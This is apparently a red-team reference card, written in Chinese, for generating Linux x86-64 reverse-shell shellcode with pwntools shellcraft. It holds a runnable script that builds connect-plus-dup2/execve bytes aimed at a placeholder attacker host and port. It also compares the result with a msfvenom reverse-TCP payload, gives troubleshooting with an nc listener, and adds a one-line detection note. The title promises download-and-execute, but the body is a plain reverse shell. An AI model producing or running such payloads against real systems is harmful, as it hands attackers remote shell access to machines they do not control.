# Linux 下载与执行片段（R-SHC-13）

- 适用系统与版本：Linux x86-64；实测 pwntools shellcraft（Kali Rolling 2026.3）。
- 前提：目标能回连攻击方；知道 `<LHOST>:<LPORT>`。
- 占位符：`<LHOST>`、`<LPORT>`。
- 证据状态：靶场实测（`work/redteam/lab-20261224/raw/run9.txt` 第 22 行）；socket 直连部分为文档核对。

## 生成 connect + dupsh 片段

```bash
# socket/connect + dup2(stdin/stdout/stderr) + execve 的拼接：
#   shellcraft.amd64.linux.connect(host, port) 生成连接桩
#   shellcraft.amd64.linux.dupsh() 生成 dup2+execve
# 用 asm() 拼成字节流
python3 - <<'PY'
from pwn import context, asm, shellcraft
context.clear(arch='amd64', os='linux')
sc = asm(shellcraft.amd64.linux.connect('127.0.0.1', 4500) + shellcraft.amd64.linux.dupsh())
print("connect+dupsh size:", len(sc))
print(sc.hex()[:80])
PY
```

实测输出：

```text
connect+dupsh size: 118
```

判读：`connect` 段是 `socket`→`connect` 两个系统调用；`dupsh` 段是 `dup2` 三次（0/1/2）+ `execve`。整体不含 libc 依赖（直接 syscall），所以不依赖目标库版本。

## 与 msfvenom 载荷的差异

- `msfvenom -p linux/x64/shell_reverse_tcp` 生成的是 staged/stageless 的 ELF 或 raw，行为相同（connect 后 dupsh），但包含额外兼容逻辑，体积 > 118 字节。
- 手写片段不含分段 stager；若网络不稳需重连，需要另做 stager。

## 失败输出与下一分支

- 连接后立即断开：监听端没开或 `dupsh` 缺 `dup2(0)`，用 `nc -lvnp <LPORT>` 看是否收到连接。
- 体积异常/地址写死：`connect(host,port)` 的 host 是定长字节串，非 ASCII 地址需另传数值地址。

## 对应检测观测

- 目标进程的外连 socket 与 `dup2`/`execve` 调用链；网络侧为固定端口 TCP 反连。

## 来源与许可

- 实测来自 Kali Rolling 2026.3 的 pwntools；shellcraft 生成逻辑见 pwntools 文档。
